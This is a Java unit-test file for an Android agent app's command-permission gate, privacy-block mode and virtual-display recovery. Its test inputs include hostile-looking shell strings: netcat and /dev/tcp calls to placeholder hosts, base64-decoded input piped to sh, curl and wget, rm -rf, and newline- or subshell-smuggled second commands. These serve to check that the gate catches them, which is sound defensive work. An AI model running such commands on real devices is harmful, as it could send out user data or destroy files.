package io.github.shellmind;

import android.content.Context;
import android.content.ContextWrapper;
import android.content.SharedPreferences;

import org.junit.After;
import org.junit.Before;
import org.junit.Test;

import java.lang.reflect.Proxy;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.concurrent.TimeUnit;

import io.github.shellmind.BgDisplayRecoveryEngine.BlockReason;
import io.github.shellmind.BgDisplayRecoveryEngine.RecoveryOutcome;
import io.github.shellmind.BgDisplayRecoveryEngine.RecoveryStatus;
import io.github.shellmind.BgDisplayRecoveryEngine.Stage;
import io.github.shellmind.BgDisplayRecoveryEngine.StageProbeResult;
import io.github.shellmind.HarnessV2Contracts.AccessMode;
import io.github.shellmind.HarnessV2Contracts.ApprovalDecision;
import io.github.shellmind.HarnessV2Contracts.InlineApprovalRequest;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

/**
 * 框架 F2 契约单测：
 * 1. 双档权限管理（STANDARD vs DSH 同款 FULL_ACCESS + explicitLocalOnly 隐私最高优 + 气泡内嵌单次审批防重放）
 * 2. 离机无电脑后台副屏 5 阶段诚实就绪探测、离线自恢复与绝不强切主屏不变量
 */
public class AccessPolicyAndBgRecoveryTest {

    @Before
    public void setUp() {
        ExecutionGuard.resetForTest();
        AccessPolicyManager.clearTransientApprovals();
    }

    @Test
    public void accessPolicy_standardMode_allowsNormalActionAndRequiresInlineApprovalForSensitiveSystemCommand() {
        AccessPolicyManager.DecisionResult normal = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.STANDARD,
                "local_status",
                "getprop ro.product.model",
                true,
                false
        );
        assertEquals(AccessPolicyManager.PolicyVerdict.ALLOWED, normal.verdict);
        assertTrue(normal.isAllowed());
        assertNull(normal.request);
        assertTrue(normal.mainScreenOn);

        AccessPolicyManager.DecisionResult sensitive = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.STANDARD,
                "shell",
                "settings put system screen_brightness 120",
                true,
                false
        );
        assertEquals(AccessPolicyManager.PolicyVerdict.NEEDS_INLINE_APPROVAL, sensitive.verdict);
        assertTrue(sensitive.needsInlineApproval());
        assertNotNull(sensitive.request);
        assertFalse(sensitive.request.approvalId.isEmpty());
        assertEquals("system_settings_write", sensitive.request.actionKind);
        assertFalse(sensitive.request.title.isEmpty());
        assertTrue(sensitive.request.commandPreview.contains("settings put"));
        assertTrue(sensitive.request.createdAtMs > 0L);
    }

    @Test
    public void accessPolicy_standardMode_catchesSubshellAndNewlineBypass() {
        AccessPolicyManager.DecisionResult newlineBypass = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.STANDARD,
                "shell",
                "echo hello\nam force-stop com.example.target",
                false,
                false
        );
        assertEquals(AccessPolicyManager.PolicyVerdict.NEEDS_INLINE_APPROVAL, newlineBypass.verdict);
        assertNotNull(newlineBypass.request);

        AccessPolicyManager.DecisionResult subshellBypass = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.STANDARD,
                "shell",
                "sh -c \"rm -rf /sdcard/tmp_demo\"",
                false,
                false
        );
        assertEquals(AccessPolicyManager.PolicyVerdict.NEEDS_INLINE_APPROVAL, subshellBypass.verdict);
        assertNotNull(subshellBypass.request);
    }

    @Test
    public void accessPolicy_fullAccessMode_allowsAllLocalAndSystemControlWithScreenContextHint() {
        AccessPolicyManager.DecisionResult settingsWrite = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.FULL_ACCESS,
                "shell",
                "settings put global stay_on_while_plugged_in 3",
                true,
                false
        );
        assertEquals(AccessPolicyManager.PolicyVerdict.ALLOWED, settingsWrite.verdict);
        assertNull(settingsWrite.request);
        assertTrue(settingsWrite.mainScreenOn);
        assertTrue(settingsWrite.contextHint.contains("亮屏"));

        AccessPolicyManager.DecisionResult forceStop = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.FULL_ACCESS,
                "shell",
                "am force-stop com.example.target",
                false,
                false
        );
        assertEquals(AccessPolicyManager.PolicyVerdict.ALLOWED, forceStop.verdict);
        assertNull(forceStop.request);
        assertFalse(forceStop.mainScreenOn);
        assertTrue(forceStop.contextHint.contains("熄屏"));
    }

    @Test
    public void accessPolicy_explicitLocalOnly_blocksOutboundEvenInFullAccess() {
        AccessPolicyManager.DecisionResult outboundBlocked = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.FULL_ACCESS,
                "remote_delegate",
                "upload summary to cloud",
                true,
                true
        );
        assertEquals(AccessPolicyManager.PolicyVerdict.BLOCKED_PRIVACY, outboundBlocked.verdict);
        assertTrue(outboundBlocked.isBlockedPrivacy());
        assertNull(outboundBlocked.request);

        AccessPolicyManager.DecisionResult localStillAllowed = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.FULL_ACCESS,
                "local_shell",
                "ls /sdcard/Documents",
                true,
                true
        );
        assertEquals(AccessPolicyManager.PolicyVerdict.ALLOWED, localStillAllowed.verdict);
    }

    @Test
    public void accessPolicy_inlineDecision_enforcesAllowOnceAndPreventsReplayOrOverride() {
        AccessPolicyManager.DecisionResult pending = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.STANDARD,
                "shell",
                "rm -f /sdcard/old.tmp",
                false,
                false
        );
        assertNotNull(pending.request);
        String approvalId = pending.request.approvalId;

        assertFalse(AccessPolicyManager.consumeApprovedOnce(approvalId));
        assertTrue(AccessPolicyManager.recordInlineDecision(
                approvalId, HarnessV2Contracts.ApprovalDecision.ALLOW_ONCE));
        assertEquals(
                HarnessV2Contracts.ApprovalDecision.ALLOW_ONCE,
                AccessPolicyManager.getRecordedDecision(approvalId)
        );

        // 单次放行：首次消费成功，二次重放必须失败
        assertTrue(AccessPolicyManager.consumeApprovedOnce(approvalId));
        assertFalse(AccessPolicyManager.consumeApprovedOnce(approvalId));
        // 已消费后不可覆写决策
        assertFalse(AccessPolicyManager.recordInlineDecision(
                approvalId, HarnessV2Contracts.ApprovalDecision.ALLOW_ONCE));

        // 拒绝分支：不得消费，且不可改写为允许
        AccessPolicyManager.DecisionResult deniedPending = AccessPolicyManager.evaluateAction(
                HarnessV2Contracts.AccessMode.STANDARD,
                "shell",
                "am force-stop com.example.demo",
                true,
                false
        );
        String denyId = deniedPending.request.approvalId;
        assertTrue(AccessPolicyManager.recordInlineDecision(
                denyId, HarnessV2Contracts.ApprovalDecision.DENY));
        assertFalse(AccessPolicyManager.consumeApprovedOnce(denyId));
        assertFalse(AccessPolicyManager.recordInlineDecision(
                denyId, HarnessV2Contracts.ApprovalDecision.ALLOW_ONCE));
    }

    @Test
    public void accessPolicy_nullContextSafelyDefaultsToStandard() {
        assertEquals(
                HarnessV2Contracts.AccessMode.STANDARD,
                AccessPolicyManager.getAccessMode(null)
        );
        AccessPolicyManager.setAccessMode(null, HarnessV2Contracts.AccessMode.FULL_ACCESS);
        assertFalse(AccessPolicyManager.isFullAccessEnabled(null));
    }

    @Test
    public void bgRecovery_probeReadiness_rejectsMainDisplayAndNeverFakesReadyOnBlackFirstFrame() {
        FakeProbeAdapter mainDisplayMisreported = new FakeProbeAdapter();
        mainDisplayMisreported.serviceAlive = true;
        mainDisplayMisreported.permissionGranted = true;
        mainDisplayMisreported.displayId = 0; // 主屏绝不可当副屏就绪
        mainDisplayMisreported.targetForeground = true;
        mainDisplayMisreported.firstFrameValid = true;

        List<BgDisplayRecoveryEngine.StageProbeResult> mainDisplayResults =
                BgDisplayRecoveryEngine.probeReadiness(mainDisplayMisreported, "com.example.browser");
        assertFalse(BgDisplayRecoveryEngine.isAllStagesPassed(mainDisplayResults));
        assertEquals(
                BgDisplayRecoveryEngine.Stage.DISPLAY_ALLOCATED,
                BgDisplayRecoveryEngine.findFirstFailedStage(mainDisplayResults)
        );

        FakeProbeAdapter blackFrame = new FakeProbeAdapter();
        blackFrame.serviceAlive = true;
        blackFrame.permissionGranted = true;
        blackFrame.displayId = 7;
        blackFrame.targetForeground = true;
        blackFrame.firstFrameValid = false;

        List<BgDisplayRecoveryEngine.StageProbeResult> blackFrameResults =
                BgDisplayRecoveryEngine.probeReadiness(blackFrame, "com.example.browser");
        assertFalse(BgDisplayRecoveryEngine.isAllStagesPassed(blackFrameResults));
        assertEquals(
                BgDisplayRecoveryEngine.Stage.FIRST_FRAME_VALID,
                BgDisplayRecoveryEngine.findFirstFailedStage(blackFrameResults)
        );
    }

    @Test
    public void bgRecovery_attemptOfflineRecovery_recoversAfterHonestReprobeWithoutTouchingMainDisplay() {
        FakeProbeAdapter adapter = new FakeProbeAdapter();
        adapter.serviceAlive = true;
        adapter.permissionGranted = true;
        adapter.displayId = -1;
        adapter.targetForeground = false;
        adapter.firstFrameValid = false;
        adapter.recreateDisplayReturnsId = 12;
        adapter.launchSucceeds = true;
        adapter.warmupSucceeds = true;

        BgDisplayRecoveryEngine.RecoveryOutcome outcome =
                BgDisplayRecoveryEngine.attemptOfflineRecovery(adapter, "com.example.browser");

        assertEquals(BgDisplayRecoveryEngine.RecoveryStatus.RECOVERED, outcome.status);
        assertTrue(outcome.isReady());
        assertEquals(12, outcome.displayId);
        assertNull(outcome.failedStage);
        assertFalse(outcome.mainDisplayTouched);
        assertTrue(BgDisplayRecoveryEngine.isAllStagesPassed(outcome.stageResults));
        assertFalse(outcome.recoveryActionsAttempted.isEmpty());
    }

    @Test
    public void bgRecovery_attemptOfflineRecovery_neverFakesReadyWhenFirstFrameStillInvalid() {
        FakeProbeAdapter adapter = new FakeProbeAdapter();
        adapter.serviceAlive = true;
        adapter.permissionGranted = true;
        adapter.displayId = 9;
        adapter.targetForeground = true;
        adapter.firstFrameValid = false;
        adapter.warmupSucceeds = false;

        BgDisplayRecoveryEngine.RecoveryOutcome outcome =
                BgDisplayRecoveryEngine.attemptOfflineRecovery(adapter, "com.example.browser");

        assertEquals(BgDisplayRecoveryEngine.RecoveryStatus.FAILED_LOCAL_DIAGNOSTIC, outcome.status);
        assertFalse(outcome.isReady());
        assertEquals(BgDisplayRecoveryEngine.Stage.FIRST_FRAME_VALID, outcome.failedStage);
        assertFalse(outcome.mainDisplayTouched);

        String diag = BgDisplayRecoveryEngine.buildLocalFailureDiagnostic(outcome);
        assertTrue(diag.contains("FIRST_FRAME_VALID"));
        assertTrue(diag.contains("mainDisplayTouched=false"));
    }

    @Test
    public void bgRecovery_deadServiceOffline_returnsNeedsUserOneTapFixAndLocalDiagnostic() {
        FakeProbeAdapter adapter = new FakeProbeAdapter();
        adapter.serviceAlive = false;
        adapter.reconnectSucceeds = false;

        BgDisplayRecoveryEngine.RecoveryOutcome outcome =
                BgDisplayRecoveryEngine.attemptOfflineRecovery(adapter, "com.example.browser");

        assertEquals(BgDisplayRecoveryEngine.RecoveryStatus.NEEDS_USER_ONE_TAP_FIX, outcome.status);
        assertTrue(outcome.needsUserOneTapFix());
        assertFalse(outcome.isReady());
        assertEquals(BgDisplayRecoveryEngine.Stage.SERVICE_ALIVE, outcome.failedStage);
        assertFalse(outcome.mainDisplayTouched);
        assertFalse(outcome.userActionHint.isEmpty());

        String diag = BgDisplayRecoveryEngine.buildLocalFailureDiagnostic(outcome);
        assertTrue(diag.contains("SERVICE_ALIVE"));
        assertTrue(diag.contains("一键修复"));
    }

    private static final String PKG = "com.example.browser";

    @After
    public void clearState() {
        ExecutionGuard.resetForTest();
        AccessPolicyManager.clearTransientApprovals();
    }

    private static AccessPolicyManager.DecisionResult shell(String input) {
        return AccessPolicyManager.evaluateAction(AccessMode.STANDARD, "shell", input, false, false);
    }

    @Test
    public void shellLexing_treatsLiteralArgumentsAsData() {
        String[] harmless = {
                "echo 'rm demo; am force-stop sample | sh -c hidden'",
                "printf '%s' '$(value) | curl https://example.invalid/'",
                "echo \"demo; settings put system key value\npm clear fake\"",
                "echo a\\;b\\|c", "echo \"\\$(text)\"", "echo 'single'\"joined\"",
                "ls '/sdcard/两个 文件; 名称'", "/system/bin/getprop ro.product.model",
                "getprop | grep model", "cmd package list packages",
                "settings --user 0 get secure a", "toybox ls /sdcard", "echo ok # rm fake"
        };
        for (String input : harmless) {
            assertTrue(input, shell(input).isAllowed());
            assertFalse(input, AccessPolicyManager.isPotentialOutboundAction("run_shell", input));
        }
        assertTrue(AccessPolicyManager.evaluateAction(AccessMode.STANDARD,
                "read_local_document", "/sdcard/文档/notes.txt", true, true).isAllowed());
    }

    @Test
    public void shellLexing_checksEachCommandAndRejectsOpaqueInputs() {
        String[] sensitive = {
                "/system/bin/rm /demo", "r\"m\" /demo", "r\\m /demo", "r\\\nm /demo",
                "toybox rm /demo", "/system/bin/busybox rm /demo", "env -- command rm /demo",
                "cmd package disable-user sample.app", "cmd activity force-stop sample.app",
                "cmd settings put global setting 0", "settings --user 0 delete secure setting",
                "echo ok & pm clear sample.app", "echo ok || /system/bin/reboot",
                "echo ok # comment\nrm /demo", "echo ok\r\nam force-stop sample.app",
                "echo ok | /system/bin/sh", "echo ok | base64 -d | sh", "cat /demo | xargs rm",
                "echo \"$(value)\"", "echo " + (char) 96 + "value" + (char) 96,
                "cat demo > other", "echo 'unbalanced", "echo dangling\\", "cmd package grant sample.app example",
                "env NAME=x sh -c \"$NAME\"", "unknown-binary --option", "/sdcard/ls /demo",
                "pm uninstall sample.app", "appops set sample.app permission allow", "echo a\0b"
        };
        for (String input : sensitive) {
            assertTrue(input, shell(input).needsInlineApproval());
        }
        assertEquals("destructive_file_op", shell("/system/bin/toybox rm /demo").request.actionKind);
        assertEquals("system_settings_write", shell("cmd settings put secure a 0").request.actionKind);
        assertTrue(AccessPolicyManager.evaluateAction(null, "delete_file", "demo", true, false).needsInlineApproval());
    }

    @Test
    public void localOnly_appliesToBothModesIncludingUnknownInterpretersAndImplicitTransfers() {
        String[][] cases = {
                {"run_shell", "/system/bin/curl example.invalid"}, {"shell", "cu\"rl\" example.invalid"},
                {"shell", "env HTTPS_PROXY=proxy.invalid echo demo"}, {"shell", "cat demo | nc example.invalid 1"},
                {"shell", "/system/bin/toybox wget example.invalid"}, {"shell", "echo dummy | base64 -d | sh"},
                {"shell", "sh -c 'echo ok'"}, {"shell", "python -c 'print(1)'"},
                {"shell", "am start -a android.intent.action.SEND"}, {"shell", "cmd activity broadcast sample"},
                {"shell", "settings put global http_proxy proxy.invalid"}, {"shell", "unrecognized"},
                {"shell", "echo \"$(dynamic)\""}, {"shell", "echo ok\nssh sample.invalid"},
                {"shell", "cat /dev/tcp/example.invalid/80"}, {"shell", "echo 'unfinished"},
                {"web_search_and_digest", "news"}, {"delegate_to_desktop_session", "hello"},
                {"fetch_return_catchup", "project"}, {"clipboard_sync", "demo"}, {"intent_share", "demo"},
                {"notif_quick_reply", "hello"}, {"open_webview", "example.invalid"},
                {"read_local_document", "https://example.invalid/file"}, {"read_file", "//example.invalid/share"},
                {"read_file", "content://provider/path"}, {"unknown_plugin", "demo"}
        };
        for (AccessMode mode : AccessMode.values()) {
            for (String[] entry : cases) {
                AccessPolicyManager.DecisionResult result = AccessPolicyManager.evaluateAction(
                        mode, entry[0], entry[1], true, true);
                assertTrue(Arrays.toString(entry), result.isBlockedPrivacy());
                assertNull(result.request);
                assertTrue(result.mainScreenOn);
            }
        }
        assertTrue(AccessPolicyManager.evaluateAction(AccessMode.FULL_ACCESS,
                "shell", "settings put system screen_brightness 100", false, true).isAllowed());
    }

    @Test
    public void approvals_rejectUnknownTamperedAndTruncatedInput() {
        assertFalse(AccessPolicyManager.recordInlineDecision("invented", ApprovalDecision.ALLOW_ONCE));
        assertFalse(AccessPolicyManager.recordInlineDecision(null, ApprovalDecision.ALLOW_ONCE));
        assertFalse(AccessPolicyManager.consumeApprovedOnce("invented"));
        String raw = "echo " + String.join("", Collections.nCopies(200, "x")) + "\nrm /demo-a";
        InlineApprovalRequest request = shell(raw).request;
        String id = request.approvalId;
        assertTrue(request.commandPreview.contains(raw));
        assertFalse(AccessPolicyManager.recordInlineDecision(" " + id, ApprovalDecision.ALLOW_ONCE));
        assertFalse(AccessPolicyManager.recordInlineDecision(id, null));
        assertTrue(AccessPolicyManager.recordInlineDecision(id, ApprovalDecision.ALLOW_ONCE));
        assertFalse(AccessPolicyManager.recordInlineDecision(id, ApprovalDecision.DENY));
        assertFalse(AccessPolicyManager.consumeApprovedOnce(id, "shell", raw + " ", false));
        assertFalse(AccessPolicyManager.consumeApprovedOnce(id, "shell", raw.replace("demo-a", "demo-b"), false));
        assertFalse(AccessPolicyManager.consumeApprovedOnce(id, "other", raw, false));
        assertFalse(AccessPolicyManager.consumeApprovedOnce(id, "shell", raw, true));
        assertTrue(AccessPolicyManager.consumeApprovedOnce(id, "shell", raw, false));
        assertFalse(AccessPolicyManager.consumeApprovedOnce(id));
        assertFalse(AccessPolicyManager.recordInlineDecision(id, ApprovalDecision.ALLOW_ONCE));
    }

    @Test
    public void approvals_expireAtOriginalDeadlineAndFailClosedOnClockRollback() {
        InlineApprovalRequest first = shell("rm /demo").request;
        long ttl = AccessPolicyManager.DEFAULT_APPROVAL_TTL_MS;
        AccessPolicyManager.pruneExpiredApprovals(first.createdAtMs + ttl - 1);
        assertTrue(AccessPolicyManager.recordInlineDecision(first.approvalId, ApprovalDecision.ALLOW_ONCE));
        AccessPolicyManager.pruneExpiredApprovals(first.createdAtMs + ttl);
        assertNull(AccessPolicyManager.getRecordedDecision(first.approvalId));
        assertFalse(AccessPolicyManager.consumeApprovedOnce(first.approvalId));
        InlineApprovalRequest second = shell("rm /demo").request;
        AccessPolicyManager.pruneExpiredApprovals(second.createdAtMs + ttl);
        assertFalse(AccessPolicyManager.recordInlineDecision(second.approvalId, ApprovalDecision.ALLOW_ONCE));
        InlineApprovalRequest third = shell("rm /demo").request;
        AccessPolicyManager.pruneExpiredApprovals(third.createdAtMs - 1);
        assertFalse(AccessPolicyManager.recordInlineDecision(third.approvalId, ApprovalDecision.ALLOW_ONCE));
    }

    @Test
    public void approvals_concurrentApprovalAndConsumptionEachHaveExactlyOneWinner() throws Exception {
        String id = shell("rm /demo").request.approvalId;
        int workers = 12;
        ExecutorService pool = Executors.newFixedThreadPool(workers);
        try {
            for (boolean approve : new boolean[]{true, false}) {
                CountDownLatch ready = new CountDownLatch(workers);
                CountDownLatch start = new CountDownLatch(1);
                List<Future<Boolean>> results = new ArrayList<>();
                for (int i = 0; i < workers; i++) {
                    results.add(pool.submit(() -> {
                        ready.countDown();
                        if (!start.await(5, TimeUnit.SECONDS)) throw new AssertionError("start timeout");
                        return approve ? AccessPolicyManager.recordInlineDecision(id, ApprovalDecision.ALLOW_ONCE)
                                : AccessPolicyManager.consumeApprovedOnce(id, "shell", "rm /demo", false);
                    }));
                }
                assertTrue(ready.await(5, TimeUnit.SECONDS));
                start.countDown();
                int winners = 0;
                for (Future<Boolean> future : results) if (future.get(5, TimeUnit.SECONDS)) winners++;
                assertEquals(1, winners);
            }
        } finally {
            pool.shutdownNow();
        }
    }

    @Test
    public void approvals_doNotSurviveTakeoverResetOrANewTurn() {
        ExecutionGuard.beginTurn(false);
        String old = shell("rm /demo").request.approvalId;
        assertTrue(AccessPolicyManager.recordInlineDecision(old, ApprovalDecision.ALLOW_ONCE));
        ExecutionGuard.beginTurn(true);
        assertFalse(AccessPolicyManager.consumeApprovedOnce(old));
        assertTrue(AccessPolicyManager.evaluateLocalAction(null, "exo_remote", "demo", false).isBlockedPrivacy());
        String current = shell("rm /demo").request.approvalId;
        assertTrue(ExecutionGuard.cancelActiveTurn("stop", true));
        assertFalse(AccessPolicyManager.recordInlineDecision(current, ApprovalDecision.ALLOW_ONCE));
        ExecutionGuard.resetForTest();
        String after = shell("rm /demo").request.approvalId;
        AccessPolicyManager.clearTransientApprovals();
        assertFalse(AccessPolicyManager.recordInlineDecision(after, ApprovalDecision.ALLOW_ONCE));
    }

    @Test
    public void privateModeSelection_persistsRoundTripInvalidatesCardsAndFailsClosed() {
        PreferencesFixture fixture = new PreferencesFixture();
        Context local = fixture.context();
        assertEquals(AccessMode.STANDARD, AccessPolicyManager.getAccessMode(local));
        assertFalse(AccessPolicyManager.trySetAccessMode(null, AccessMode.FULL_ACCESS));
        String id = shell("rm /demo").request.approvalId;
        assertTrue(AccessPolicyManager.recordInlineDecision(id, ApprovalDecision.ALLOW_ONCE));
        assertTrue(AccessPolicyManager.trySetAccessMode(local, AccessMode.FULL_ACCESS));
        assertTrue(AccessPolicyManager.isFullAccessEnabled(fixture.context()));
        assertFalse(AccessPolicyManager.consumeApprovedOnce(id));
        assertEquals(AccessPolicyManager.PREFS_NAME, fixture.prefsName);
        assertEquals("full_access", fixture.values.get(AccessPolicyManager.KEY_ACCESS_MODE));
        assertTrue((Long) fixture.values.get(AccessPolicyManager.KEY_MODE_UPDATED_AT_MS) > 0L);
        assertTrue(AccessPolicyManager.evaluateLocalAction(local, "shell", "rm /demo", false).isAllowed());
        assertTrue(AccessPolicyManager.evaluateLocalAction(local, "exo_remote", "demo", true).isBlockedPrivacy());
        AccessPolicyManager.setAccessMode(local, AccessMode.STANDARD);
        assertEquals("standard", fixture.values.get(AccessPolicyManager.KEY_ACCESS_MODE));
        assertFalse(AccessPolicyManager.isFullAccessEnabled(fixture.context()));
        fixture.values.put(AccessPolicyManager.KEY_ACCESS_MODE, "unknown_mode");
        assertFalse(AccessPolicyManager.isFullAccessEnabled(local));
        fixture.commitWorks = false;
        assertFalse(AccessPolicyManager.trySetAccessMode(local, AccessMode.FULL_ACCESS));
        assertFalse(AccessPolicyManager.isFullAccessEnabled(local));
        fixture.commitWorks = true;
        assertTrue(AccessPolicyManager.trySetAccessMode(local, null));
        assertEquals(AccessMode.STANDARD, AccessPolicyManager.getAccessMode(local));
    }

    private static final class PreferencesFixture {
        final Map<String, Object> values = new HashMap<>();
        boolean commitWorks = true;
        String prefsName;

        Context context() {
            return new ContextWrapper(null) {
                @Override public SharedPreferences getSharedPreferences(String name, int mode) {
                    assertEquals(Context.MODE_PRIVATE, mode);
                    prefsName = name;
                    return (SharedPreferences) Proxy.newProxyInstance(SharedPreferences.class.getClassLoader(),
                            new Class<?>[]{SharedPreferences.class}, (proxy, method, args) -> {
                                switch (method.getName()) {
                                    case "getString": case "getLong": case "getInt":
                                        return values.getOrDefault(args[0], args[1]);
                                    case "edit":
                                        return editor();
                                    default: throw new AssertionError(method.getName());
                                }
                            });
                }
            };
        }

        private SharedPreferences.Editor editor() {
            Map<String, Object> staged = new HashMap<>();
            return (SharedPreferences.Editor) Proxy.newProxyInstance(SharedPreferences.Editor.class.getClassLoader(),
                    new Class<?>[]{SharedPreferences.Editor.class}, (proxy, method, args) -> {
                        switch (method.getName()) {
                            case "putString": case "putInt": case "putLong":
                                staged.put((String) args[0], args[1]);
                                return proxy;
                            case "commit":
                                values.putAll(staged); // 模拟落盘失败时 Android 仍刷新内存副本
                                return commitWorks;
                            default: throw new AssertionError(method.getName());
                        }
                    });
        }
    }

    private static FakeProbeAdapter readyProbe() {
        FakeProbeAdapter probe = new FakeProbeAdapter();
        probe.serviceAlive = probe.permissionGranted = probe.targetForeground = probe.firstFrameValid = true;
        probe.displayId = 7;
        return probe;
    }

    private static RecoveryOutcome recover(FakeProbeAdapter probe) {
        return BgDisplayRecoveryEngine.attemptOfflineRecovery(probe, PKG);
    }

    private static String error(RecoveryOutcome result) {
        return result.stageResults.get(result.failedStage.order - 1).errorCode;
    }

    @Test
    public void recovery_alreadyReadyIsReadOnlyAndEvidenceIsImmutable() {
        FakeProbeAdapter probe = readyProbe();
        RecoveryOutcome result = recover(probe);
        assertEquals(RecoveryStatus.READY, result.status);
        assertTrue(result.ready);
        assertTrue(result.recoveryActionsAttempted.isEmpty());
        assertTrue(probe.pauses.isEmpty());
        assertEquals(7, result.displayId);
        assertEquals(5, result.stageResults.size());
        assertFalse(result.mainDisplayTouched);
        org.junit.Assert.assertThrows(UnsupportedOperationException.class, () -> result.stageResults.clear());
        org.junit.Assert.assertThrows(UnsupportedOperationException.class, () -> result.recoveryActionsAttempted.add("x"));
    }

    @Test
    public void recovery_cascadesFiveDistinctStepsAndRechecksEveryPrerequisite() {
        FakeProbeAdapter probe = new FakeProbeAdapter();
        probe.reconnectSucceeds = probe.refreshPermissionSucceeds = true;
        probe.recreateDisplayReturnsId = 14;
        probe.launchSucceeds = probe.warmupSucceeds = true;
        RecoveryOutcome result = recover(probe);
        assertTrue(result.ready);
        assertEquals(RecoveryStatus.RECOVERED, result.status);
        assertEquals(14, result.displayId);
        assertEquals(Arrays.asList("reconnect_daemon_service", "refresh_permission_binding",
                "recreate_virtual_display", "launch_target_on_virtual_display", "warmup_first_frame"),
                result.recoveryActionsAttempted);
        assertTrue(probe.serviceChecks >= 6);
        assertTrue(probe.permissionChecks >= 5);
        assertEquals(5, probe.pauses.size());
        assertFalse(result.mainDisplayTouched);
    }

    @Test
    public void recovery_permissionRefreshIsNotPermissionGrant() {
        FakeProbeAdapter failed = readyProbe();
        failed.permissionGranted = false;
        RecoveryOutcome denied = recover(failed);
        assertEquals(RecoveryStatus.NEEDS_USER_ONE_TAP_FIX, denied.status);
        assertEquals(Stage.PERMISSION_GRANTED, denied.failedStage);
        assertEquals(0, failed.displayChecks);
        assertEquals(0, failed.frameChecks);
        assertEquals("SKIPPED_PREVIOUS_STAGE_FAILED", denied.stageResults.get(2).errorCode);
        assertEquals(Arrays.asList(120L, 240L), failed.pauses);

        FakeProbeAdapter liar = new FakeProbeAdapter() {
            @Override public boolean tryRefreshPermissionBinding() { return true; }
        };
        liar.serviceAlive = true;
        assertEquals("PERMISSION_DENIED", error(recover(liar)));
        assertEquals(0, liar.displayChecks);

        FakeProbeAdapter refreshed = readyProbe();
        refreshed.permissionGranted = false;
        refreshed.refreshPermissionSucceeds = true;
        RecoveryOutcome result = recover(refreshed);
        assertTrue(result.ready);
        assertEquals(Collections.singletonList("refresh_permission_binding"), result.recoveryActionsAttempted);
    }

    @Test
    public void recovery_blackFirstFrameRetriesAreBoundedAndCanObserveDelayedRendering() {
        FakeProbeAdapter dark = readyProbe();
        dark.firstFrameValid = false;
        RecoveryOutcome failed = recover(dark);
        assertEquals("FIRST_FRAME_INVALID", error(failed));
        assertEquals(Arrays.asList(120L, 240L, 480L), dark.pauses);
        assertEquals(4, dark.frameChecks);
        assertEquals(3, failed.recoveryActionsAttempted.size());
        assertEquals(0, dark.launchAttempts);

        FakeProbeAdapter delayed = new FakeProbeAdapter() {
            @Override public boolean isFirstFrameValid(int id) { return ++frameChecks == 3; }
        };
        delayed.serviceAlive = delayed.permissionGranted = delayed.targetForeground = true;
        delayed.displayId = 9;
        assertEquals(RecoveryStatus.RECOVERED, recover(delayed).status);
        assertEquals(Arrays.asList(120L, 240L), delayed.pauses);
    }

    @Test
    public void recovery_acceptedLaunchDoesNotTriggerASecondLaunchOrPrematureFrameSampling() {
        FakeProbeAdapter slow = new FakeProbeAdapter() {
            @Override public boolean tryLaunchTargetOnVirtualDisplay(int id, String pkg) {
                launchAttempts++;
                return true;
            }
        };
        slow.serviceAlive = slow.permissionGranted = true;
        slow.displayId = 9;
        assertEquals(Stage.TARGET_APP_FOREGROUND, recover(slow).failedStage);
        assertEquals(1, slow.launchAttempts);
        assertEquals(0, slow.frameChecks);
    }

    @Test
    public void recovery_neverTreatsReportedOrRecreatedMainDisplayAsASecondaryDisplay() {
        FakeProbeAdapter main = readyProbe();
        main.displayId = 0;
        main.recreateDisplayReturnsId = 7;
        RecoveryOutcome stopped = recover(main);
        assertEquals("MAIN_DISPLAY_REJECTED", error(stopped));
        assertTrue(stopped.recoveryActionsAttempted.isEmpty());
        assertEquals(0, main.frameChecks);
        assertEquals(0, main.launchAttempts);

        FakeProbeAdapter wrong = new FakeProbeAdapter() {
            @Override public int tryRecreateVirtualDisplay() { return 0; }
        };
        wrong.serviceAlive = wrong.permissionGranted = true;
        assertEquals("MAIN_DISPLAY_REJECTED", error(recover(wrong)));
        assertEquals(0, wrong.launchAttempts);
        assertEquals(0, wrong.frameChecks);
    }

    @Test
    public void recovery_revokedPermissionChangedDisplayAndSkippedStagesCannotAppearReady() {
        FakeProbeAdapter switched = new FakeProbeAdapter() {
            @Override public boolean isFirstFrameValid(int id) {
                displayId = 0;
                return true;
            }
        };
        switched.serviceAlive = switched.permissionGranted = switched.targetForeground = true;
        switched.displayId = 7;
        RecoveryOutcome result = recover(switched);
        assertFalse(result.ready);
        assertEquals("DISPLAY_CHANGED", error(result));
        assertEquals(0, switched.launchAttempts);
        FakeProbeAdapter revoked = new FakeProbeAdapter() {
            @Override public boolean isFirstFrameValid(int id) {
                permissionGranted = false;
                return true;
            }
        };
        revoked.serviceAlive = revoked.permissionGranted = revoked.targetForeground = true;
        revoked.displayId = 8;
        assertEquals(Stage.PERMISSION_GRANTED, recover(revoked).failedStage);
        List<StageProbeResult> evidence = new ArrayList<>(recover(readyProbe()).stageResults);
        evidence.set(4, StageProbeResult.pass(Stage.FIRST_FRAME_VALID, "other", 42, 1L));
        assertFalse(BgDisplayRecoveryEngine.isAllStagesPassed(evidence));
        evidence.set(4, evidence.get(3));
        assertFalse(BgDisplayRecoveryEngine.isAllStagesPassed(evidence));
        assertFalse(BgDisplayRecoveryEngine.isAllStagesPassed(null));
        RecoveryOutcome forged = new RecoveryOutcome(RecoveryStatus.READY, PKG, 99, null,
                recover(readyProbe()).stageResults, null, "", "", 0);
        assertFalse(forged.ready);
        assertEquals(RecoveryStatus.FAILED_LOCAL_DIAGNOSTIC, forged.status);
    }

    @Test
